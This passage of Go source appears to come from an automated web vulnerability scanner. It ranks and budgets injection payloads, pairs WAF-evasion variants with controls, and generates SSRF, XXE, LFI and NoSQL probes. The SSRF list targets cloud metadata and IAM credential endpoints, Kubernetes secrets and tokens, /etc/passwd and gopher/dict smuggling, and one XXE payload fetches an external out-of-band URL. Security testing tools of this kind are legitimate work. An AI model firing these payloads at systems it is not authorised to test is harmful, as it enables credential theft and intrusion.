		}
	}
	return out
}

func sortPayloads(payloads []Payload) {
	sort.SliceStable(payloads, func(i, j int) bool {
		if payloads[i].Priority != payloads[j].Priority {
			return payloads[i].Priority > payloads[j].Priority
		}
		if payloads[i].BudgetCost != payloads[j].BudgetCost {
			return payloads[i].BudgetCost < payloads[j].BudgetCost
		}
		if payloads[i].Family != payloads[j].Family {
			return payloads[i].Family < payloads[j].Family
		}
		if payloads[i].Variant != payloads[j].Variant {
			return payloads[i].Variant < payloads[j].Variant
		}
		return payloads[i].SemanticKey < payloads[j].SemanticKey
	})
}

func selectPayloads(payloads []Payload, limit int) ([]Payload, int) {
	selected := make([]Payload, 0, len(payloads))
	offensive := make([]Payload, 0, len(payloads))
	adaptedNegControls := map[string]Payload{}
	for _, p := range payloads {
		if p.IsNegativeControl && p.WAFAdapted && p.ControlFor != "" {
			adaptedNegControls[p.ControlFor] = p
			continue
		}
		if p.IsControl || p.IsNegativeControl {
			selected = append(selected, p)
			continue
		}
		offensive = append(offensive, p)
	}
	viable := offensive[:0]
	for _, p := range offensive {
		if p.WAFAdapted {
			if _, ok := adaptedNegControls[p.SemanticKey]; !ok {
				continue
			}
		}
		viable = append(viable, p)
	}
	offensive = viable
	if limit <= 0 {
		selected = append(selected, offensive...)
		for _, p := range offensive {
			if neg, ok := adaptedNegControls[p.SemanticKey]; ok {
				selected = append(selected, neg)
			}
		}
		used := payloadCost(offensive)
		sortPayloads(selected)
		return selected, used
	}

	type familyChoice struct {
		family string
		index  int
		p      Payload
		score  int
	}
	buckets := map[string][]Payload{}
	for _, p := range offensive {
		buckets[p.Family] = append(buckets[p.Family], p)
	}
	choices := make([]familyChoice, 0, len(buckets))
	for family, bucket := range buckets {
		best := 0
		bestScore := coverageScore(bucket[0])
		for i := 1; i < len(bucket); i++ {
			score := coverageScore(bucket[i])
			if score > bestScore || (score == bestScore && bucket[i].BudgetCost < bucket[best].BudgetCost) {
				best, bestScore = i, score
			}
		}
		choices = append(choices, familyChoice{family: family, index: best, p: bucket[best], score: bestScore})
	}
	sort.Slice(choices, func(i, j int) bool {
		if choices[i].score != choices[j].score {
			return choices[i].score > choices[j].score
		}
		return choices[i].family < choices[j].family
	})

	used := 0
	chosen := map[string]struct{}{}
	selectedOriginalByKey := map[string]bool{}
	for _, choice := range choices {
		pair, pairCost, ok := wafPairForSelection(choice.p, offensive, selectedOriginalByKey)
		if !ok || used+pairCost > limit {
			continue
		}
		for _, p := range pair {
			if _, ok := chosen[p.SemanticKey]; ok {
				continue
			}
			selected = append(selected, p)
			used += p.BudgetCost
			chosen[p.SemanticKey] = struct{}{}
			if !p.WAFAdapted {
				selectedOriginalByKey[baseVariantKey(p)] = true
			}
		}
	}
	for _, p := range offensive {
		if _, ok := chosen[p.SemanticKey]; ok {
			continue
		}
		pair, pairCost, ok := wafPairForSelection(p, offensive, selectedOriginalByKey)
		if !ok || used+pairCost > limit {
			continue
		}
		for _, candidate := range pair {
			if _, ok := chosen[candidate.SemanticKey]; ok {
				continue
			}
			selected = append(selected, candidate)
			used += candidate.BudgetCost
			chosen[candidate.SemanticKey] = struct{}{}
			if !candidate.WAFAdapted {
				selectedOriginalByKey[baseVariantKey(candidate)] = true
			}
		}
	}
	// Append the corresponding mutated negative control for any selected WAF-adapted payload
	for _, p := range selected {
		if p.WAFAdapted && !p.IsNegativeControl {
			if neg, ok := adaptedNegControls[p.SemanticKey]; ok {
				selected = append(selected, neg)
			}
		}
	}
	sortPayloads(selected)
	return selected, used
}

func wafPairForSelection(p Payload, offensive []Payload, selectedOriginalByKey map[string]bool) ([]Payload, int, bool) {
	if !p.WAFAdapted {
		return []Payload{p}, p.BudgetCost, true
	}
	key := baseVariantKey(p)
	if selectedOriginalByKey[key] {
		return []Payload{p}, p.BudgetCost, true
	}
	original, ok := findOriginalForWAFAdapted(p, offensive)
	if !ok {
		return nil, 0, false
	}
	return []Payload{original, p}, original.BudgetCost + p.BudgetCost, true
}

func findOriginalForWAFAdapted(adapted Payload, offensive []Payload) (Payload, bool) {
	key := baseVariantKey(adapted)
	for _, p := range offensive {
		if p.WAFAdapted || p.IsControl || p.IsNegativeControl {
			continue
		}
		if baseVariantKey(p) == key {
			return p, true
		}
	}
	return Payload{}, false
}

func baseVariantKey(p Payload) string {
	variant := p.Variant
	if idx := strings.Index(variant, "_neg_control"); idx >= 0 {
		variant = variant[:idx]
	}
	if idx := strings.Index(variant, "_waf_"); idx >= 0 {
		variant = variant[:idx]
	}
	return strings.Join([]string{
		strings.ToLower(strings.TrimSpace(p.Family)),
		strings.ToLower(strings.TrimSpace(p.VulnClass)),
		strings.ToLower(strings.TrimSpace(p.ExpectedSignal)),
		strings.ToLower(strings.TrimSpace(p.VerificationStrategy)),
		strings.ToLower(strings.TrimSpace(variant)),
	}, "|")
}

func coverageScore(p Payload) int {
	return p.Priority*10 - p.BudgetCost*25
}

func payloadCost(payloads []Payload) int {
	used := 0
	for _, p := range payloads {
		used += p.BudgetCost
	}
	return used
}

func estimateRequests(payloads []Payload) int {
	total := 0
	for _, p := range payloads {
		total += p.EstimatedRequests
	}
	return total
}

func estimatedRequestsForPayload(pl Payload) int {
	if pl.IsControl || pl.IsNegativeControl {
		return 1
	}
	switch {
	case strings.Contains(pl.VerificationStrategy, "timing"):
		return 3
	case strings.Contains(pl.VerificationStrategy, "oast") || strings.Contains(pl.ExpectedSignal, "oast"):
		return 1
	case strings.Contains(pl.VerificationStrategy, "differential"):
		return 2
	case strings.Contains(pl.VerificationStrategy, "template_eval"):
		return 2
	default:
		return 1
	}
}

func inferTechnique(pl Payload) Technique {
	if pl.IsControl || pl.IsNegativeControl {
		return TechniqueBaseline
	}
	if pl.WAFAdapted {
		return TechniqueWAFMutation
	}
	haystack := strings.ToLower(pl.VerificationStrategy + " " + pl.ExpectedSignal + " " + pl.Variant)
	switch {
	case strings.Contains(haystack, "oast") || strings.Contains(haystack, "blind"):
		return TechniqueOAST
	case strings.Contains(haystack, "timing") || strings.Contains(haystack, "sleep") || strings.Contains(haystack, "delay"):
		return TechniqueTiming
	case pl.Family == "xss":
		return TechniqueContext
	default:
		return TechniqueDifferential
	}
}

func inferProbeRole(pl Payload) ProbeRole {
	switch {
	case pl.IsNegativeControl:
		return ProbeRoleNegative
	case pl.IsControl:
		return ProbeRoleBaseline
	case strings.Contains(strings.ToLower(pl.ExpectedSignal), "oast"):
		return ProbeRoleOAST
	default:
		return ProbeRolePositive
	}
}

func transportEncodingForProfile(profile reflection.ReflectionProfile) string {
	loc := strings.ToLower(strings.TrimSpace(profile.ParameterLocation))
	ct := strings.ToLower(strings.TrimSpace(profile.ContentType))
	switch {
	case strings.Contains(ct, "json") || loc == "json" || loc == "graphql":
		return "json"
	case loc == "query" || loc == "form" || loc == "path":
		return loc
	case loc == "multipart":
		return "multipart"
	case loc == "header" || loc == "cookie":
		return loc
	default:
		return "raw"
	}
}

func buildTestCases(payloads []Payload) []TestCase {
	out := make([]TestCase, 0, len(payloads))
	for _, p := range payloads {
		if p.Family != "sqli" {
			continue
		}
		steps := []ProbeStep{
			{
				Role:              p.ProbeRole,
				Payload:           p,
				ExpectedSignal:    p.ExpectedSignal,
				EstimatedRequests: p.EstimatedRequests,
			},
		}
		out = append(out, TestCase{
			ID:                p.SemanticKey,
			VulnClass:         p.VulnClass,
			Technique:         p.Technique,
			ProbeRole:         p.ProbeRole,
			Steps:             steps,
			Payloads:          []Payload{p},
			EstimatedRequests: p.EstimatedRequests,
			ShadowOnly:        true,
		})
	}
	return out
}

func compareShadow(payloads []Payload, testCases []TestCase, budgetUsed int) ShadowComparison {
	shadow := ShadowComparison{
		LegacyPayloads: len(payloads), TestCases: len(testCases),
		LegacyBudget: budgetUsed, EstimatedRequests: estimateRequests(payloads),
	}
	payloadKeys := map[string]bool{}
	for _, p := range payloads {
		if p.Family == "sqli" {
			shadow.SQLiLegacyPayloads++
		}
		payloadKeys[p.SemanticKey] = true
	}
	shadow.SQLiTestCases = len(testCases)
	for _, tc := range testCases {
		for _, p := range tc.Payloads {
			if p.ControlFor != "" && !payloadKeys[p.ControlFor] {
				shadow.OrphanControls++
			}
		}
	}
	return shadow
}

func UpdateLearning(learn LearningProfile, family, outcome string) LearningProfile {
	switch outcome {
	case "worked":
		learn.Worked = appendUnique(learn.Worked, family)
	case "blocked":
		learn.Blocked = appendUnique(learn.Blocked, family)
	case "noisy":
		learn.Noisy = appendUnique(learn.Noisy, family)
	case "false_positive":
		learn.FalsePositive = appendUnique(learn.FalsePositive, family)
	}
	return learn
}

func appendUnique(items []string, v string) []string {
	for _, i := range items {
		if i == v {
			return items
		}
	}
	return append(items, v)
}

// GenerateGroupB builds SSRF/LFI/XXE payloads with optional WAF-adapted variants.
func GenerateGroupB(vulnClass, oastURL string, waf WAFHints) []Payload {
	return GenerateGroupBForProfile(vulnClass, oastURL, waf, reflection.ReflectionProfile{Context: reflection.ContextUnknown, ParameterLocation: "raw"})
}

// GenerateGroupBForProfile accounts for the actual request builder's transport
// encoding so query/form variants do not gain an unintended extra URL layer.
func GenerateGroupBForProfile(vulnClass, oastURL string, waf WAFHints, profile reflection.ReflectionProfile) []Payload {
	var base []Payload
	switch vulnClass {
	case "ssrf":
		base = ssrfPayloads(oastURL)
	case "lfi":
		base = lfiPayloads(oastURL)
	case "xxe":
		base = xxePayloads(oastURL)
	default:
		return nil
	}
	in := Input{Profile: profile, WAF: waf}
	for i := range base {
		base[i] = normalizePayload(base[i], in.Profile)
	}
	all := append(base, wafEvasionVariants(in, base)...)
	all = semanticDedupe(all)
	sortPayloads(all)
	return all
}

func ssrfPayloads(oastURL string) []Payload {
	probes := []struct {
		variant, value, signal string
		priority               int
	}{
		{"internal_ip", "http://127.0.0.1/", "internal_ip", 80},
		{"internal_localhost", "http://localhost/", "internal_ip", 80},
		{"internal_ip_decimal", "http://2130706433/", "internal_ip", 78},
		{"internal_ip_hex", "http://0x7f000001/", "internal_ip", 78},
		{"internal_ip_octal", "http://0177.0.0.1/", "internal_ip", 78},
		{"internal_ip_ipv6", "http://[::1]/", "internal_ip", 77},
		{"internal_ip_ipv6_compat", "http://[0000:0000:0000:0000:0000:ffff:7f00:0001]/", "internal_ip", 76},
		{"internal_ip_ipv4_mapped", "http://[::ffff:127.0.0.1]/", "internal_ip", 77},
		{"internal_ip_trailing_dot", "http://127.0.0.1./", "internal_ip", 76},
		{"internal_localhost_trailing_dot", "http://localhost./", "internal_ip", 76},
		{"internal_ip_mixed_radix", "http://0177.0.0.0x1/", "internal_ip", 76},
		{"internal_ip_dword_overflow", "http://4294967297/", "internal_ip", 74},
		{"internal_ip_zero", "http://0.0.0.0/", "internal_ip", 76},
		{"internal_ip_short", "http://127.1/", "internal_ip", 75},
		{"internal_127_port", "http://127.0.0.1:8080/", "internal_ip", 78},
		{"internal_localhost_port", "http://localhost:8080/", "internal_ip", 78},
		{"aws_metadata", "http://169.254.169.254/latest/meta-data/", "aws_metadata", 85},
		{"aws_iam_credentials", "http://169.254.169.254/latest/meta-data/iam/security-credentials/", "aws_metadata", 85},
		{"aws_dynamic_identity", "http://169.254.169.254/latest/dynamic/instance-identity/document", "aws_metadata", 84},
		{"aws_metadata_decimal", "http://2852039166/latest/meta-data/", "aws_metadata", 83},
		{"aws_metadata_hex", "http://0xa9fea9fe/latest/meta-data/", "aws_metadata", 83},
		{"aws_metadata_octal", "http://0251.0372.0251.0372/latest/meta-data/", "aws_metadata", 83},
		{"aws_metadata_ipv4_mapped", "http://[::ffff:169.254.169.254]/latest/meta-data/", "aws_metadata", 83},
		{"aws_metadata_trailing_dot", "http://169.254.169.254./latest/meta-data/", "aws_metadata", 82},
		{"aws_imds_v2_token", "http://169.254.169.254/latest/api/token", "aws_metadata", 82},
		{"aws_ipv6_imds", "http://[fd00:ec2::254]/latest/meta-data/", "aws_metadata", 81},
		{"openstack_metadata", "http://169.254.169.254/openstack/latest/meta_data.json", "openstack_metadata", 79},
		{"url_userinfo_confusion_imds", "http://example.com@169.254.169.254/latest/meta-data/", "aws_metadata", 79},
		{"url_fragment_confusion_imds", "http://169.254.169.254#@example.com/latest/meta-data/", "aws_metadata", 75},
		{"url_userinfo_confusion_local", "http://example.com@127.0.0.1/", "internal_ip", 76},
		{"gcp_metadata", "http://metadata.google.internal/computeMetadata/v1/", "gcp_metadata", 82},
		{"gcp_token", "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token", "gcp_metadata", 82},
		{"azure_metadata", "http://169.254.169.254/metadata/instance?api-version=2021-02-01", "azure_metadata", 82},
		{"azure_token", "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/", "azure_metadata", 82},
		{"alibaba_metadata", "http://100.100.100.200/latest/meta-data/", "alibaba_metadata", 80},
		{"do_metadata", "http://169.254.169.254/metadata/v1.json", "do_metadata", 80},
		{"oracle_metadata", "http://192.0.0.192/latest/meta-data/", "oracle_metadata", 80},
		{"tencent_metadata", "http://metadata.tencentyun.com/latest/meta-data/", "tencent_metadata", 80},
		{"packet_metadata", "http://metadata.packet.net/metadata", "packet_metadata", 79},
		{"kubernetes_internal_secrets", "https://kubernetes.default.svc/api/v1/namespaces/default/secrets", "internal_ip", 79},
		{"kubernetes_service_token", "file:///var/run/secrets/kubernetes.io/serviceaccount/token", "internal_ip", 79},
		{"file_scheme_passwd", "file:///etc/passwd", "internal_ip", 76},
		{"file_scheme_win_ini", "file:///c:/windows/win.ini", "internal_ip", 75},
		{"netdoc_scheme_passwd", "netdoc:///etc/passwd", "internal_ip", 73},
		{"docker_api", "http://127.0.0.1:2375/version", "internal_ip", 76},
		{"consul_api", "http://127.0.0.1:8500/v1/agent/self", "internal_ip", 76},
		{"protocol_smuggling_redis", "gopher://127.0.0.1:6379/_PING%0d%0a", "protocol_smuggling", 70},
		{"protocol_smuggling_dict", "dict://127.0.0.1:11211/stat", "protocol_smuggling", 70},
		{"protocol_smuggling_ldap", "ldap://127.0.0.1:389/o=base", "protocol_smuggling", 70},
		{"dns_rebind_nip_io", "http://127.0.0.1.nip.io/", "internal_ip", 75},
		{"dns_rebind_imds_nip_io", "http://169.254.169.254.nip.io/latest/meta-data/", "aws_metadata", 75},
	}
	var out []Payload
	for _, pr := range probes {
		out = append(out, groupBPayload("ssrf", pr.variant, pr.value, pr.signal, pr.priority, 2))
	}
	if strings.TrimSpace(oastURL) != "" {
		out = append(out, groupBPayload("ssrf", "blind_oast", oastURL, "blind_oast", 75, 2))
	}
	return out
}

func lfiPayloads(oastURL string) []Payload {
	var out []Payload
	for i, p := range deeptraversal.Payloads() {
		priority := 84 - i
		if priority < 58 {
			priority = 58
		}
		out = append(out, groupBPayload("lfi", p.Variant, p.Value, p.Signal, priority, 2))
	}
	if strings.TrimSpace(oastURL) != "" {
		out = append(out, groupBPayload("lfi", "rfi_oast", oastURL, "rfi_oast", 72, 2))
	}
	return out
}

func nosqlPayloads(p reflection.ReflectionProfile) []Payload {
	var out []Payload
	probes := nosql.ProbesForTarget(p.Parameter, p.EndpointURL, p.ContentType, p.Method)
	for _, probe := range probes {
		prio := nosqlPriority(probe)
		out = append(out, Payload{
			Value: nosqlPayloadValue(probe, p.Parameter), VulnClass: "nosql", Variant: probe.Name, Family: "nosql",
			ExpectedSignal: probe.Signal, Priority: prio, BudgetCost: 2,
			VerificationStrategy: "differential_compare", NoiseLevel: "medium",
			TransportEncoding: nosqlTransportEncoding(probe),
		})
	}
	return out
}

func nosqlPayloadValue(probe nosql.Probe, parameter string) string {
	if probe.Value != "" {
		return probe.Value
	}
	if probe.Mode == "bracket_query" {
		op, val := nosql.BracketOperator(probe.Name)
		return parameter + "[" + op + "]=" + val
	}
	return probe.Name
}

func nosqlPriority(probe nosql.Probe) int {
	switch probe.Signal {
	case "auth_bypass":
		return 78
	case "operator_injection":
		return 72
	case "regex_injection":
		return 68
	case "where_injection":
		return 64
	case "js_injection":
		return 62
	case "bracket_injection":
		return 66
	default:
		return 60
	}
}

func nosqlTransportEncoding(probe nosql.Probe) string {
	switch probe.Mode {
	case "json_body":
		return "json"
	case "bracket_query":
		return "query"
	default:
		return ""
	}
}

func shouldIncludeNoSQLi(in Input) bool {
	if techUnknown(in) {
		// Secure default: when tech stack is unknown, enable NoSQLi if the
		// request content type is JSON (highly indicative of NoSQL APIs) or
		// empty, to safely extend coverage while keeping false positive/budget
		// costs minimal on legacy form endpoints.
		ct := strings.ToLower(in.Profile.ContentType)
		return ct == "" || strings.Contains(ct, "json")
	}
	return true
}

func xxePayloads(oastURL string) []Payload {
	out := []Payload{
		groupBPayload("xxe", "classic_entity", `<!DOCTYPE foo [<!ENTITY xxe "AKCA_XXE_TEST">]><root>&xxe;</root>`, "classic_entity", 84, 2),
		groupBPayload("xxe", "error_based_file_entity", `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///akca-xxe-proof-file">]><root>&xxe;</root>`, "error_based_file_entity", 82, 2),
		// SOAP XXE payload must be standard-compliant. DOCTYPE must be placed before the root soap:Envelope element.
		groupBPayload("xxe", "soap_xxe", `<?xml version="1.0"?><!DOCTYPE soap:Envelope [<!ENTITY xxe "AKCA_XXE_TEST">]><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><foo>&xxe;</foo></soap:Body></soap:Envelope>`, "soap_xxe", 78, 2),
		groupBPayload("xxe", "svg_xxe", `<?xml version="1.0" standalone="yes"?><!DOCTYPE test [ <!ENTITY xxe "AKCA_XXE_TEST" > ]><svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" version="1.1"><text font-size="16" x="0" y="16">&xxe;</text></svg>`, "classic_entity", 80, 2),
	}
	if strings.TrimSpace(oastURL) != "" {
		body := `<!DOCTYPE foo [<!ENTITY % x SYSTEM "` + oastURL + `"><!ENTITY call SYSTEM "file:///nonexistent">%x;]><root/>`
		out = append(out, groupBPayload("xxe", "blind_oast", body, "blind_oast", 76, 2))
	}
	return out
}

func groupBPayload(vulnClass, variant, value, signal string, priority, cost int) Payload {
	return Payload{
		Value: value, VulnClass: vulnClass, Variant: variant, Family: vulnClass,
		ExpectedSignal: signal, Encoding: "none", Priority: priority, NoiseLevel: "medium",
		BudgetCost: cost, VerificationStrategy: "differential_compare",
		SelectionReason: vulnClass + " group B probe", RiskLevel: "active",
	}
}
